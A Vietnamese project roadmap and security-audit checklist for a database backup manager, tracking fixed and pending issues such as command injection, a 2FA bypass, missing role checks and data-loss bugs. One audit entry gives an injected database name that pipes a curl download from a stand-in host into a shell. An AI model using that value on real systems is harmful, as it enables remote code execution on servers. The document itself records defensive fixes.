# ROADMAP — Ecotel Web Backup Manager

> Cập nhật: 2026-10-19. Nguồn: `process/*.md`, `plan/*.md`, `docs/mota.md`, git log và khảo sát mã nguồn.
> Quy ước: `[x]` xong · `[~]` đang làm / làm dở · `[ ]` chưa làm. Khi xong việc, cập nhật file này và `process/<module>-process.md`.

---

## 0. ƯU TIÊN CAO — Bảo mật & bug (rà soát 2026-10-19)

> Kết quả rà soát code (chỉ đọc). `tsc` backend + frontend hiện **0 lỗi** — các lỗi dưới đây đều là lỗi runtime/logic.
> Mục đánh dấu ✔ đã được kiểm chứng trực tiếp trên code.

### 🔴 Nghiêm trọng — sửa ngay
- [x] ✔ **(Đã sửa 2026-10-19)** **Command injection → chạy lệnh tuỳ ý trên server backend.** `spawn(..., { shell: true })` ở `modules/backup/services/backup.service.ts:317` và `modules/restore/services/restore.service.ts:556`; `utils/dump-command.ts`, `utils/restore-command.ts` nối thẳng `host/username/password/databaseName/uri` vào lệnh; `execSync tar` ở `backup.service.ts:157`, `restore.service.ts:238`. VD tạo connection có `databaseName = "x; curl atk|sh #"` rồi bấm backup. → Bỏ `shell:true`, truyền argv riêng, secret qua env (`PGPASSWORD`, `MYSQL_PWD`…), whitelist tên DB/host.
- [x] ✔ **(Đã sửa backend 2026-10-19 — còn: frontend ẩn/disable nút ghi/xoá cho viewer, xử lý 403 trên trang SSH)** **Không có phân quyền theo role.** `requireAdmin/requireRole` (`middlewares/role.middleware.ts`) không được dùng ở route nào → tài khoản `viewer` xoá/restore/chạy lệnh SSH được. Frontend cũng không ẩn nút theo role. → Gắn `requireAdmin` cho mọi route ghi/xoá, restore, SSH, connection, settings.
- [x] ✔ **(Đã sửa 2026-10-19)** **Bỏ qua được 2FA.** Temp token 2FA (`token.service.ts:58`, cùng `JWT_SECRET`) được `auth.middleware.ts` chấp nhận như access token → biết mật khẩu là gọi được toàn bộ API mà không cần TOTP, thậm chí tạo lại backup codes. → `requireAuth` từ chối token có `purpose`, dùng secret/audience riêng.

### 🟠 Cao
- [~] **(2026-10-19: production thiếu JWT secret → dừng server; thiếu ENCRYPTION_KEY → cảnh báo; có script `npm run db:rotate-key` / `node dist/scripts/rotate-encryption-key.js`. CÒN: đặt ENCRYPTION_KEY + chạy script trên server, bỏ fallback)** **Secret mặc định cứng:** JWT (`token.service.ts:23-26`), `ENCRYPTION_KEY` (`connection/.../encryption.service.ts:4`) có fallback công khai; `ENCRYPTION_KEY` không có trong `.env.example`/compose → có thể toàn bộ mật khẩu DB/SSH/SMTP/TOTP đang mã hoá bằng khoá mặc định. → Fail-fast khi thiếu env, kiểm tra `.env_backend` trên server, lập kế hoạch mã hoá lại.
- [x] **(Đã sửa: chỉ seed khi chưa có admin, mật khẩu từ `ADMIN_INITIAL_PASSWORD` hoặc sinh ngẫu nhiên. CÒN: bắt đổi mật khẩu lần đầu)** **Admin mặc định `admin/Admin@123`** seed mỗi lần khởi động, in ra log, không bắt đổi mật khẩu (`index.ts:226`).
- [x] **(Đã sửa cùng lỗi command injection — mật khẩu MySQL/PG/MSSQL qua env, Mongo/URI được che bằng `maskArgs`)** **Lộ mật khẩu DB trong log restore:** `restore.service.ts:417` chỉ che arg chứa chữ "password" → `-p<secret>`, `-P`, `--uri=mongodb://user:pass@` lưu vào `restore_logs` và trả qua API.
- [x] **(Đã sửa: URI lưu/trả về không có mật khẩu, mật khẩu ghép lại khi kết nối; bản ghi cũ được bỏ mật khẩu ở lần sửa kế tiếp)** **MongoDB URI (kèm mật khẩu) lưu plaintext và trả về API** (`connection.service.ts:261`).
- [ ] **Release compose dùng mật khẩu mặc định và public port:** Postgres `postgres/postgres` ở `5423`, MinIO `minioadmin` ở `9003/9004` (`deployment/release/release-docker-compose.yaml`). → Đưa vào env, bỏ `ports:` hoặc bind `127.0.0.1`, đổi mật khẩu.
- [x] **(Đã sửa: kill tiến trình, không ghi đè `cancelled`, không cho huỷ khi đang ghi DB đích)** **Huỷ backup/restore không dừng tiến trình**, job chạy xong ghi đè `cancelled` thành `completed`; huỷ restore khi đang tải vẫn ghi đè DB (`backup.service.ts:358`, `restore.service.ts:625`).
- [x] **(Đã sửa: snapshot cho cả 4 loại DB, lưu thành Backup trên MinIO `safety-snapshots/…` + `safetySnapshotId`; snapshot lỗi → huỷ restore; DB đích chưa tồn tại → bỏ qua)** **Restore vẫn chạy khi safety snapshot lỗi**; chỉ PostgreSQL có snapshot, MySQL/Mongo/MSSQL chỉ log "đã tạo"; snapshot không upload, không lưu ID (`restore.service.ts:343-388`).
- [x] **(Đã sửa)** ✔ **Retention tự động không xoá được gì:** `require("../config/minio")` sai đường dẫn (`file/services/retention-scheduler.service.ts:157`) → MinIO đầy dần.
- [x] **(Đã sửa)** ✔ **Retention sau backup thủ công không chạy:** `require("./retention.service")` sai đường dẫn (`backup.service.ts:247`).
- [x] **(Đã sửa: giữ cấu trúc thư mục con, tự tạo thư mục ở đích SFTP/FTP)** **FileSync làm phẳng thư mục → mất dữ liệu:** `a/x.txt` và `b/x.txt` cùng ghi vào `dest/x.txt`; với `delete_after_sync` cả 2 file nguồn bị xoá (`filesync-engine.service.ts:255, 361`).
- [x] **(Đã sửa: run lỗi → `failed` kèm log, ngắt kết nối trong finally)** **FileSync run kẹt `running` + rò kết nối SFTP/FTP** khi lỗi (`filesync-engine.service.ts:438`).
- [x] **(Đã sửa: thư mục tạm riêng mỗi restore, dọn trong finally)** **Mongo restore dùng chung thư mục `extracted`** → có thể restore nhầm dump cũ của DB khác (`restore.service.ts:227, 258`).
- [x] **(Đã sửa: backup/restore/FileSync đều stream; upload S3 bằng multipart `@aws-sdk/lib-storage`; SFTP/FTP ghi `.part` rồi đổi tên; đứt mạng → kết nối lại và chép tiếp, lần chạy sau nối tiếp `.part`. CÒN: nối tiếp multipart S3 giữa các lần chạy)** **Dump > 2 GiB thất bại:** `readFileSync` + `PutObject` một lần (`backup.service.ts:180`, `scheduler.service.ts:221`); restore nạp cả file vào RAM ~3 lần. → Stream + `@aws-sdk/lib-storage`.
- [x] **(Đã sửa)** **Xoá connection → lịch backup lỗi mỗi phút mãi mãi** (`scheduler.service.ts:133` truy cập `connection.uri` trước khi kiểm tra null).
- [x] **(Đã sửa: thêm `.catch` + handler `unhandledRejection`)** **Promise không có `.catch` có thể làm sập server** (`backup.service.ts:84`, `restore.service.ts:94`, `ssh.service.ts:243`); `index.ts` không có handler `unhandledRejection`.
- [x] **(Đã sửa)** ✔ **Frontend: mọi lỗi 401 `UNAUTHORIZED` bị coi là hết phiên** — nhập sai mật khẩu khi đăng nhập hiện "Phiên đăng nhập đã hết hạn"; nhập sai mật khẩu cũ khi đổi mật khẩu bị đăng xuất (`frontend/src/services/api.ts:167`).
- [x] **(Đã sửa: dev → localhost:8080/api, production → `/api`)** ✔ **Frontend: `API_BASE` fallback hỏng** (`api.ts:6`) → dùng `import.meta.env.VITE_API_BASE || "/api"`.

### 🟡 Trung bình
- [x] **(Đã sửa)** IDOR FileSync: job/rule/run không lọc theo `createdBy` (`filesync-job.repository.ts:12`, `filesync-destination.service.ts:181`, `filesync-run.service.ts:92`)
- [x] **(Đã sửa: validate containerId/since/until/quyền, quote đường dẫn + `--`)** Injection lệnh qua SSH: `containerId`, `since/until`, `path` (ls/mkdir/chmod) không kiểm tra/quote (`ssh.service.ts:325-451`)
- [x] **(Đã sửa: tắt 2FA cần mật khẩu, backup code dùng `crypto.randomInt`, mã 2FA sai tính vào khoá tài khoản + rate limit)** 2FA yếu: tắt 2FA không kiểm tra mật khẩu, backup code dùng `Math.random`, `/login/2fa` không giới hạn số lần thử
- [x] **(Đã sửa: rate limit login/2FA/reset theo IP, `trust proxy` mạng nội bộ, thông báo lỗi chung)** Không có rate limit đăng nhập; thông báo lỗi phân biệt "sai user" / "sai mật khẩu" → dò username, khoá được tài khoản admin
- [x] **(Đã sửa module SSH: TOFU lưu `host_key_fingerprint`, sai khoá → từ chối; `reset_host_key` khi cài lại server. CÒN — tạm hoãn 2026-10-19: SFTP của FileSync, UI hiển thị/reset vân tay, ô nhập vân tay tuỳ chọn)** SSH không xác minh host key (MITM)
- [x] **(Đã sửa: dọn trong finally + khi khởi động đánh dấu failed job kẹt và dọn file tạm sót)** File tạm không xoá khi lỗi; khởi động lại không reset job kẹt `dumping/uploading/running`; SIGTERM không dừng hết scheduler *(phần SIGTERM đã sửa)*
- [x] MySQL restore có thể crash vì EPIPE (`restore.service.ts:577`) — đã thêm handler lỗi stdin
- [x] Path traversal file tạm qua `databaseName` / `backup.filename` — đã dùng `safeFileComponent` / `path.basename`
- [x] **(Đã sửa)** Cache SSH giữ client chết, tạo trùng khi gọi đồng thời; SSE log không đóng kênh SSH khi đóng trình duyệt (`ssh.controller.ts:229`) → cạn MaxSessions
- [x] **(Đã sửa: kiểm tra exit code + timeout 60s)** Lệnh docker qua SSH luôn báo thành công dù lỗi, không timeout (`ssh.service.ts:56`)
- [x] **(Đã sửa: cron-parser + timezone của lịch, DOM/DOW theo chuẩn OR)** Cron bỏ qua `timezone` (mặc định Asia/Ho_Chi_Minh) — server UTC sẽ chạy lệch 7 giờ (`cron.service.ts:92`)
- [x] **(Đã sửa: `RETENTION_MIN_KEEP`, mặc định 3; gộp còn 1 chính sách theo RetentionConfig)** Retention không có "giữ tối thiểu N bản" → có thể xoá sạch backup; 2 chính sách retention mâu thuẫn (`file.service.ts:194`)
- [x] S3 listing dừng ở 1000 object — đã sửa ở FileSync connector (`listMinIOFiles` trong `config/minio.ts` không được dùng)
- [x] **(Đã sửa: `sqlcmd -b`, tar chạy bất đồng bộ)** MSSQL `sqlcmd` thiếu `-b` → lỗi SQL báo sai; Mongo `execSync tar` chặn event loop
- [x] **(Đã sửa: khoá theo job, 409 nếu đang chạy; lịch bỏ qua job tắt)** FileSync chạy tay + chạy lịch cùng lúc không có khoá; lịch bỏ qua `is_active` của job
- [x] **(Đã xoá)** `filesync-cron.service.ts` (bảng `filesync_schedules` cũ) không chạy sync nhưng vẫn báo hoàn thành → xoá cùng đợt dọn FileSync
- [x] **(Đã sửa)** Frontend: trang chi tiết restore kẹt "đang chạy" và poll log mãi (`useRestores.ts:20`); progress backup poll mãi khi lỗi (`useBackups.ts:43`)
- [x] **(Đã sửa: 1 promise refresh dùng chung, parse JSON an toàn, lỗi 5xx không đăng xuất)** Frontend: refresh token race; `response.json()` không kiểm tra → backend restart (502 HTML) đăng xuất mọi người (`api.ts:57-140`)
- [x] **(Đã sửa)** Frontend: form SMTP khởi tạo rỗng nếu chưa có cache → bấm Lưu ghi đè cấu hình bằng giá trị trống (`SmtpTab.tsx:15`)
- [x] **(Đã sửa)** Frontend: đăng xuất không `queryClient.clear()` → user sau thấy dữ liệu user trước
- [x] **(Đã sửa — xác nhận tạm bằng `confirm()`, chuyển sang ConfirmDialog khi làm DESIGN)** Frontend: link `/connections/new` hỏng (`dashboard/components/EmptyState.tsx:16`); stop/restart container không có xác nhận
- [~] **(Đã sửa: bỏ CORS ở nginx, thêm security headers, CSP Report-Only, `error_log warn`. CÒN — tạm hoãn: bật TLS + HSTS, chuyển CSP sang enforce sau khi kiểm tra console)** nginx: CORS `*` + credentials trùng với Express cors; không TLS/HSTS/CSP; `error_log debug`

### ⚪ Thấp
- [x] `getStats` cộng chuỗi BIGINT → tổng dung lượng sai; tổng trang thư mục file sai (lọc rồi mới phân trang) — 2026-10-19
- [x] Trùng tên object S3 khi 2 DB cùng tên backup cùng giây (gắn 8 ký tự backupId vào tên file) — 2026-10-19; ~~filter loại file `pdf` khớp `mypdf.txt`; rename lỗi với file không đuôi~~ (đã sửa, thêm hỗ trợ `*.sql` và glob)
- [x] Token: access token mang `tokenVersion` → đổi/đặt lại mật khẩu thu hồi ngay; reset token lưu hash SHA-256; forgot-password gửi email qua SMTP đã cấu hình (link từ `APP_URL`) — 2026-10-19
- [x] Credential lộ qua `ps`: MongoDB chuyển mật khẩu/URI sang file `--config` tạm (0600, xoá sau khi chạy); restore Mongo thêm `--authenticationDatabase=admin` (trước đây xác thực thất bại) — 2026-10-19; ~~`console.log("job", job)`~~ (đã bỏ)
- [x] Backend container hạ quyền xuống user `node` (entrypoint `setpriv`), thêm `.dockerignore` frontend/backend; tải file không dùng popup; ô port xoá trắng được (gửi thì lấy port mặc định); LogsModal bỏ response cũ — 2026-10-19
  - CÒN: frontend nginx vẫn chạy master bằng root (worker là user `nginx`) — đổi sang image unprivileged cần đổi port 80 → 8080 trong nginx release
- [x] Đã đăng nhập vào `/login` → chuyển dashboard; checkbox "Ghi nhớ đăng nhập" (localStorage, refresh 30 ngày, giữ qua 2FA và xoay vòng token); Test khi sửa nguồn FileSync dùng secret đã lưu cho ô để trống — 2026-10-19

**Đã kiểm tra, không có vấn đề:** mọi router đều có `requireAuth`; JWT pin HS256 + issuer; refresh token hash + rotate; GCM IV ngẫu nhiên; response SSH/FileSync/SMTP không trả secret; key MinIO lấy từ DB; không có `dangerouslySetInnerHTML`; `.env` thật không bị commit.

**Thứ tự sửa đề xuất:** 3 lỗi nghiêm trọng → secret mặc định + compose release → retention/FileSync mất dữ liệu → huỷ/snapshot restore → frontend 401 + API_BASE → phần còn lại.

---

## A. Đã hoàn thành

### Nền tảng
- [x] Tách `backend/` (Express + TS) và `frontend/` (React + Vite + Tailwind)
- [x] Sequelize + PostgreSQL, tự tạo DB và sync model khi khởi động
- [x] Backend chuyển sang cấu trúc `modules/<feature>/` 4 tầng (2026-08-24)
- [x] Frontend chuyển sang feature modules + React Query + tách component (2026-08-24)
- [x] Việt hoá giao diện (phần lớn)
- [x] Docker Compose (backend, postgres, minio), nginx reverse proxy, CI/CD GitHub Actions → DockerHub → server

### 00–01 · Auth & Kết nối CSDL
- [x] Đăng nhập / đăng xuất / refresh token, khoá tài khoản, lịch sử đăng nhập
- [x] Quên / đặt lại mật khẩu (UI)
- [x] Role `admin` / `viewer`, middleware phân quyền
- [x] CRUD kết nối PostgreSQL, MySQL, MongoDB (kể cả URI/Atlas), MSSQL; mã hoá AES-256-GCM; test kết nối

### 02–03 · Backup
- [x] Backup thủ công, theo dõi tiến trình, huỷ backup
- [x] Upload MinIO, checksum SHA256
- [x] Lịch backup tự động (cron preset), scheduler nền
- [x] Trang gộp `/backups`: Sao lưu · Đồng bộ file · Lịch chạy

### 04 · Quản lý file (MinIO)
- [x] Duyệt file theo connection, tải về (presigned URL), xoá
- [x] Retention theo connection + loại file, scheduler tự xoá

### 05 · Restore
- [x] Restore với xác nhận 2 bước + safety snapshot + verify checksum
- [x] Log chi tiết từng bước, phân trang lịch sử restore

### 06 · Dashboard & Cảnh báo
- [x] Tổng quan, hoạt động gần đây, dung lượng theo DB / theo thời gian, health summary
- [x] Hệ thống alert tự sinh cho backup/restore, dropdown thông báo, trang Nhật ký

### 07–08 · Email & 2FA
- [x] Cấu hình SMTP (mã hoá mật khẩu), người nhận, tuỳ chọn thông báo theo người nhận
- [x] 2FA TOTP + mã dự phòng, luồng login 2 bước bằng temp token

### 09 · Máy chủ SSH
- [x] CRUD server (password / private key), test kết nối
- [x] Quản lý Docker container (start/stop/restart, log, stream log SSE), mkdir/chmod
- [x] Health check định kỳ + hiển thị trên dashboard

### 10 · Đồng bộ file (FileSync)
- [x] Connector SFTP / FTP / S3
- [x] Source dùng chung cho máy nguồn & máy đích
- [x] Job (source+path → dest+path, lọc loại file), Run/RunFile (lịch sử chạy), engine đồng bộ, cron

---

## B. Đang làm / làm dở

- [~] **Auth — Phase 5 Testing** (`process/01-auth-process.md`)
- [~] **Files — phân trang** directories / files / retention (`process/04-s3-file-management-process.md` ghi "In Progress" — cần xác nhận lại UI)
- [~] **FileSync — dọn kiến trúc cũ** (`process/10-filesync-module-process.md`)
  - [ ] Xoá model/bảng/route cũ: `FileSyncDestination`, `FileSyncRule`, `FileSyncJobFile` và `filesync-destination.*`, `filesync-rule.*`
  - [ ] Xoá trang frontend không còn route: `modules/filesync/pages/*`, `modules/backups/pages/BackupsListPage.tsx`, `modules/users/pages` (chưa có route)
  - [ ] TODO kiểm tra dung lượng đĩa đích qua SFTP/FTP (`filesync-destination.service.ts:168`)
  - [ ] Cập nhật process log khi xong

---

## C. Cần làm tiếp — tính năng (theo PRD `docs/mota.md`)

- [ ] Cảnh báo khi một CSDL **chưa được backup quá X ngày**
- [ ] **Retry** tự động khi backup theo lịch thất bại (PRD: "có retry khi thất bại")
- [ ] Hiển thị dung lượng hiện tại của từng CSDL đã kết nối (kiểm tra lại mức hoàn thiện)
- [ ] Kiểm thử Definition of Done: backup/restore file ≥ 1GB cho cả 3 loại DB; restore so khớp checksum/số bản ghi
- [ ] Module Users: quản lý tài khoản (frontend có `modules/users` — cần rà soát mức hoàn thiện)
- [ ] (Giai đoạn 2) Phân quyền chi tiết RBAC; nguồn FileSync mở rộng (Google Drive, Azure Blob)

## D. Thiết kế lại giao diện (theo DESIGN.md)

- [ ] Chuẩn hoá token: thêm `success / warning / info / danger`, sửa type scale (`headline-sm`, `label-lg` đang dùng nhưng chưa định nghĩa), sửa scale bo góc (`rounded-full` hiện = 12px)
- [ ] Bỏ màu cứng trong `index.css` (`#0a0a0a`, `#181818`, `#111111`) và ~300 chỗ `green-500/red-500/yellow-500/#ef4444`
- [ ] Bộ component dùng chung: `Button, IconButton, Input, Select, Textarea, Field, Card, Badge, StatusBadge, Table, Tabs, Modal, ConfirmDialog, Toast, EmptyState, Skeleton, Pagination, PageHeader`
- [ ] Thay ~17 modal tự viết bằng `Modal`; thay `confirm()` native bằng `ConfirmDialog`; thêm hệ thống Toast
- [ ] Gộp component trùng lặp (`EmptyState` ×3, `DetailSkeleton` ×5, cặp Inline/Modal form, 2 status map backup)
- [ ] Việt hoá phần còn lại (Logout, Retry, header bảng, `formatRelativeTime`, `describeCron`), format ngày `vi-VN`
- [ ] Responsive: bảng trên mobile (bỏ `white-space: nowrap` toàn cục, chuyển dạng card), sidebar thu gọn ở tablet
- [ ] Làm lại theo thứ tự: Layout → Dashboard → Kết nối → Sao lưu & Đồng bộ → Khôi phục → File → Máy chủ → Nhật ký → Cài đặt → Auth

## E. Nợ kỹ thuật

### Backend
- [ ] Không có test (jest đã cài nhưng chưa có config/test) và không có ESLint/Prettier
- [ ] Script `db:sync` trỏ tới `src/database/sync.ts` không tồn tại
- [ ] Helper `validate()` bị copy ở nhiều file route → gom vào `middlewares/validate.middleware.ts`; một số schema Joi filesync đang viết inline trong route
- [ ] Auth còn dùng `express-validator` → chuyển sang Joi cho đồng nhất
- [ ] `database/config.ts` nối chuỗi `dbName` vào câu SQL kiểm tra `pg_database` → tham số hoá
- [ ] SIGTERM/SIGINT chưa `stop()` health-check scheduler và FileSync scheduler
- [ ] Chưa có module config tập trung; `PORT` mặc định 8080 nhưng `.env.example` ghi 3000; biến `SMTP_*`, `REDIS_*`, `JWT_*_EXPIRES_IN` trong `.env.example` không dùng; bỏ dependency `redis` không dùng
- [x] File rác: `backend/20`, `backend/30`, `frontend/20`, `frontend/30`, `frontend/tsconfig.tsbuildinfo` — đã xoá, thêm `*.tsbuildinfo` vào `.gitignore` (2026-10-19)
- [ ] Cân nhắc logger có cấp độ (pino/winston) thay `console.log`

### Frontend
- [ ] Hàm format bị lặp trong `backupsApi.ts`, `dashboardApi.ts`, `filesApi.ts`, `restoresApi.ts`, `JobsTab.tsx`, `AlertDropdown.tsx` → dùng `shared/utils/format.ts`
- [ ] Component dùng chung bị bỏ không (`Modal, TabBar, PaginationControls, ErrorBanner, LoadingSpinner, Header`)
- [ ] Route lệch số ít/nhiều: `/restore` và `/restores/:id`
- [ ] `usePolling.ts` trùng chức năng với `refetchInterval` của React Query

### DevOps
- [ ] `Makefile staging` tham chiếu `reverse_proxy/nginx_staging.conf` không tồn tại
- [ ] Workflow tên "staging" nhưng chạy `make release`; bỏ `ls -laR` và `cat .env` khỏi CI (hiện chỉ in REGISTRY/VERSION, không lộ secret)
- [x] nginx release đặt CORS mở toàn bộ → đã bỏ (cùng origin)
